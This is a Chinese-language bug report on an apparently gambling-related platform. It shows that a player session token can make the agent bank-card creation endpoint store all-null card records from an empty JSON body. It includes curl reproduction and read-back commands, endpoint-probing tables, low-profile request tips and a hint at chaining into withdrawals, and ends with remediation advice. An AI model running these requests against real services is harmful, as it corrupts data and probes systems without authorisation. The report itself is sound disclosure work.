# 代理建卡接口 `AgentBankCardCreateReq` 零字段校验：空 JSON `{}` 即插入全 null 银行卡记录

## 0. 一句话结论

`POST /api/platform/agent/new-agent-front/f` → `AgentFrontController.createBank(AgentBankCardCreateReq)`
对 DTO **不做任何必填 / 格式 / 一致性校验**：空 JSON `{}` 直接返回 `code:200 success`，
并向数据库插入一条 `bank_code / bank_name / username / card_number` 全为 `null` 的银行卡记录（`status=1` 生效态）。
任意**普通玩家**会话即可反复调用写入脏数据。

定级 low：数据完整性缺陷 + 客户端零声明写面暴露，**无越权、无资金影响**。

## 1. 前置条件

- 任意一个有效**普通玩家**会话 token（`user_type=2` / `iz_agent=false` 即可，无需代理或后台权限）。
- 目标取主站 302 落点（`<主域>` → `https://h5.<域名>/` 形态），同后端 `tenant=<租户号>`。
- 固定请求头（缺 token 会退化成 `code:4001`，缺 Tenant 会串租户）：

  ```
  token: <玩家token>
  Tenant: <租户号>
  Souce: game-h5          # 站方拼写就是 Souce（不是 Source）
  l: zh-CN
  v: 2.0.0
  ```
- 限速 ≥3s/req；`requests` 用 `trust_env=False`，`curl` 用 `--noproxy '*'`；UA 用正常 Chrome。
- 写入归属由 token 上下文决定（`agent_id` 取自 token），**不能**通过该端点写他人卡。

## 2. 三档 oracle 定层（必做，否则会把静态兜底误判成穿透）

| 探测 | 预期回显 | 含义 |
|---|---|---|
| `GET /api/platform/agent/new-agent-front/f` | 200 / 88B `{"code":500,"message":"Request method 'GET' is not supported","status":"fail","data":{}}` | 真实 POST-only 路由，不是静态兜底 |
| `POST` 同路径（无 body） | 200 / 245B `{"code":500,"message":"Required request body is missing: public net.ubet.common.base.UbetResult<?> net.ubet.platform.controller.agent.AgentFrontController.createBank(net.ubet.common.core.domain.AgentBankCardCreateReq)",...}` | 已进 Spring 参数绑定层，Controller + DTO 全类名泄露 |
| `GET /api/platform/agent/new-agent-front/zzz-nonexistent-<rand>` | 200 / 115B `"No static resource agent/new-agent-front/zzz-nonexistent-<rand>."` | 未部署路径基线（与上两条文案/体积明确不同） |
| 同路径去 `token` | 200 / 94B `{"code":4001,...,"message":"You are not logged in, please log in first"}` | 需 token，但**只校验 token 有效性**，不校验业务字段 |

## 3. 决定性命中：空 JSON 即被受理

```bash
T=<玩家token>; H=https://<h5落点域>; N=<租户号>
curl -sk --noproxy '*' -X POST "$H/api/platform/agent/new-agent-front/f" \
  -H "token: $T" -H "Tenant: $N" -H 'Souce: game-h5' -H 'l: zh-CN' -H 'v: 2.0.0' \
  -H 'Content-Type: application/json' --data '{}' \
  -w '\n[%{http_code} %{size_download}B]\n'
# → HTTP 200 / 61B
#   {"code":200,"message":"success","status":"success","data":{}}
```

## 4. 写后读回（不可省：否则 success 可能只是静默返回）

```bash
# 同一 token 打该子树的列表路由（客户端从未声明过这个读口）
curl -sk --noproxy '*' "$H/api/platform/agent/new-agent-front/h" \
  -H "token: $T" -H "Tenant: $N" -H 'Souce: game-h5' -H 'l: zh-CN' -H 'v: 2.0.0'
```

实测（两发 `{}` 前后对照）：

```json
{"code":200,"message":"success","status":"success","data":{
  "total":2,
  "list":[
    {"id":209,"agent_id":63375,"user_login":null,"bank_code":null,"bank_name":null,
     "username":null,"card_number":null,"select_name":null,"subbranch":null,
     "status":1,"remark":null},
    {"id":210,"agent_id":63375,"user_login":null,"bank_code":null,"bank_name":null,
     "username":null,"card_number":null,"select_name":null,"subbranch":null,
     "status":1,"remark":null}
  ],
  "meta":{"pagination":{"count":2,"total":2,"per_page":10,"current_page":1,"total_pages":1}}}}
```

判据三件套：
1. 调用前同一路由 `total:0 / list:[]`，两发 `{}` 后 `total:2`；
2. 两条记录 `id` 自增连续（209/210），`agent_id` 等于 token 上下文账号 id（与 `GET /api/platform/agent/new-agent-front/a` 返回的 id 一致）；
3. `status=1` 为默认生效态，不是草稿态 —— 空记录直接对业务可见。

## 5. 影响边界（不夸大）

**已确证**：该端点对 `AgentBankCardCreateReq` 无任何必填/格式/一致性校验；空 JSON 即可插入全 null 银行卡记录并置 `status=1`；普通玩家会话可反复调用；写入归属由 token 决定。

**未确证 / 无影响**：
- 不涉及资金变动：写前后 `profile coin=0.0000 / score=0`，`/finance/withdraw/info` 的 `coin=0.0000 / available_withdrawal=0.0000` 均无变化。
- 全 null 卡号记录能否被后续提现流程引用**尚未验证**（若提现链按 `bank_id` 取卡而不校验 `card_number` 非空，则可能成为提现链的一环，需另派意图）。
- 不构成越权：不能通过该端点写他人卡（`agent_id` 由 token 决定）。

**证伪条件**：若 `createBank` 在业务上允许"先建占位卡后补录"，且全 null 记录被下游提现/绑卡校验强制拒绝，则本条应降为"缺少必填校验的表单健壮性问题"。

## 6. 失败时的常见原因

| 回显 | 原因 / 处置 |
|---|---|
| 94B `code:4001` / `You are not logged in` | token 失效，或漏了 `Tenant` / `Souce` 头 |
| 115B `No static resource ...` | 路径拼错（不是真实 handler），注意前缀是 `/api/platform/agent/...` |
| 245B `Required request body is missing` | 这是**正判据**（真实 handler），不是失败 |
| `{}` 返回 400 / 参数校验错误 | 服务端已加 `@Valid` 必填校验 ⇒ 视为已修复 |
| 200 但列表 total 不变 | 打到了不同租户（Tenant 头串了），或读口与写口不是同一 agent 上下文 |

## 7. 修复建议

- `AgentBankCardCreateReq` 加 `@NotBlank` / `@Pattern`（`bank_code` / `bank_name` / `username` / `card_number` 必填 + 格式校验）；
- `createBank` 前置校验 agent 已通过审批；
- 该端点应纳入需要审批/风控的写面清单（当前与已声明端点共用同一鉴权风格，只校验 token 有效性）。